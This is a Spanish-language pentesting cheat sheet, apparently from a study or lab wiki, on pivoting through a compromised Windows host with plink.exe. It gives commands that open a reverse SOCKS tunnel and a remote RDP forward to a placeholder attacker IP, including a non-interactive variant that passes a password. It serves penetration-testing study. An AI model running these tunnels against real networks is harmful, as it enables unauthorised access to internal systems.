---
tags:
  - pivoting
  - windows
  - ssh
---
## Conceptos Clave (TL;DR)

* **plink.exe** es el cliente SSH de línea de comandos de PuTTY; permite hacer port forwarding desde un pivote **Windows** sin cliente SSH nativo.
* Se usa para crear un túnel dinámico (SOCKS) o reenvíos remotos desde una máquina Windows comprometida hacia nuestro atacante.
* Alternativa cuando el pivote es Windows antiguo sin OpenSSH; se sube `plink.exe` y se lanza el túnel.
* Habitualmente se combina con un servidor SSH en el atacante para montar un reverse SOCKS/forward.

## Herramientas Clave

* **plink.exe**: Cliente SSH portable para Windows.
* **Servidor SSH en el atacante**: Extremo al que conecta plink.

## Metodología Paso a Paso

### Fase 1: Preparar el extremo atacante
Tener un servidor SSH corriendo en el atacante donde plink se conectará.

### Fase 2: Subir plink al pivote Windows
Transferir `plink.exe` al host comprometido.

### Fase 3: Montar el túnel
Lanzar plink con reenvío dinámico (SOCKS) o remoto hacia el atacante y usarlo con proxychains.

## Cheat Sheet de Comandos

```cmd
REM Reverse dynamic (SOCKS) desde el pivote Windows hacia el atacante
plink.exe -ssh -D 9050 user@<ATTACKER_IP>

REM Remote port forward: exponer un servicio interno en el atacante
plink.exe -ssh -R 3389:10.10.20.50:3389 user@<ATTACKER_IP>

REM Modo no interactivo (aceptar host key y pasar password)
cmd.exe /c echo y | plink.exe -ssh -D 9050 -pw <PASS> user@<ATTACKER_IP>
```

```bash
# En el atacante, usar el SOCKS con proxychains
# /etc/proxychains.conf -> socks5 127.0.0.1 9050
proxychains xfreerdp /v:10.10.20.50
```

## "Gotchas" y Troubleshooting

* **Host key prompt**: En no interactivo, `echo y |` acepta la clave del host; sin esto plink se cuelga esperando confirmación.
* **Pivote Windows**: plink es la opción cuando el pivote es Windows sin OpenSSH; en Windows 10+/Server 2019 ya suele haber `ssh.exe` nativo.
* **Credenciales**: `-pw` pasa la contraseña en claro (queda en histórico/proceso); usar sólo en labs o con claves cuando sea posible.
